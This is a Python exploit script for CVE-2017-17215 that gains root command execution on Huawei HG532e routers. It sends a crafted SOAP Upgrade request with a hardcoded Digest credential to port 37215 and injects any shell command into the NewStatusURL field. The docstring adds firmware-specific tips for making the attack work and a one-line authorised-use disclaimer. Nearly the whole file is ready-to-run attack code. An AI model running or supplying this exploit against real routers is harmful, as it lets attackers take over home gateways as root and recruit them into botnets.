#!/usr/bin/env python3
"""Single-shot command execution against the HG532e UPnP/TR-064 service.

CVE-2017-17215: NewStatusURL / NewDownloadURL are interpolated into

    upg -g -U <NewDownloadURL> -t '1 Firmware Upgrade Image' -c upnp -r <NewStatusURL> -d -b

and passed to system() as root.

Notes specific to V100R001C176B011
----------------------------------
* The service URN is ``urn:www-huawei-com:service:DeviceUpgrade:1``, not the
  ``schemas-upnp-org`` namespaces used by the public PoCs.
* The web ``admin`` Digest is accepted at HTTP level but rejected by the SOAP
  dispatcher. The precomputed Digest below (``dslf-config``) is accepted.
* Execution is blind: there is no stdout. Use a side effect (timing, a file,
  a daemon that survives) to observe it.
* A foreground blocking command wedges the single-threaded daemon on :37215.

Use only on equipment you own or are authorised to test.
"""
import argparse
import time

import requests

SERVICE = "urn:www-huawei-com:service:DeviceUpgrade:1"

# Precomputed Digest from the public CVE-2017-17215 PoC. The device accepts it.
AUTH = (
    "Digest username=dslf-config, realm=HuaweiHomeGateway, "
    "nonce=88645cefb1f9ede0e336e3569d75ee30, uri=/ctrlt/DeviceUpgrade_1, "
    "response=3612f843a42db38f48f59d2a3597e19c, algorithm=MD5, "
    "qop=auth, nc=00000001, cnonce=248d1a2560100669"
)

TEMPLATE = """<?xml version="1.0" ?>
<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" s:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
<s:Body>
<u:Upgrade xmlns:u="{service}">
<NewDownloadURL>{download}</NewDownloadURL>
<NewStatusURL>{status}</NewStatusURL>
</u:Upgrade>
</s:Body>
</s:Envelope>"""


def run(host: str, command: str, download: str, timeout: float) -> None:
    url = f"http://{host}:37215/ctrlt/DeviceUpgrade_1"
    body = TEMPLATE.format(service=SERVICE, download=download, status=command)

    started = time.time()
    resp = requests.post(
        url,
        data=body,
        headers={
            "Authorization": AUTH,
            "Content-Type": 'text/xml; charset="utf-8"',
            "SOAPAction": f'"{SERVICE}#Upgrade"',
        },
        timeout=timeout,
    )
    elapsed = time.time() - started

    print(f"http={resp.status_code} time={elapsed:.3f}s")
    print(resp.text[:400])


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("command", help="shell command to run (wrapped in $() by default)")
    ap.add_argument("--host", default="192.168.1.1")
    ap.add_argument("--raw", action="store_true",
                    help="send the command verbatim instead of wrapping it in $()")
    ap.add_argument("--download", default="http://192.168.1.2:9/fw.bin",
                    help="NewDownloadURL; point it at a closed port so upg fails fast")
    ap.add_argument("--timeout", type=float, default=20.0)
    args = ap.parse_args()

    command = args.command if args.raw else f"$({args.command})"
    run(args.host, command, args.download, args.timeout)


if __name__ == "__main__":
    main()
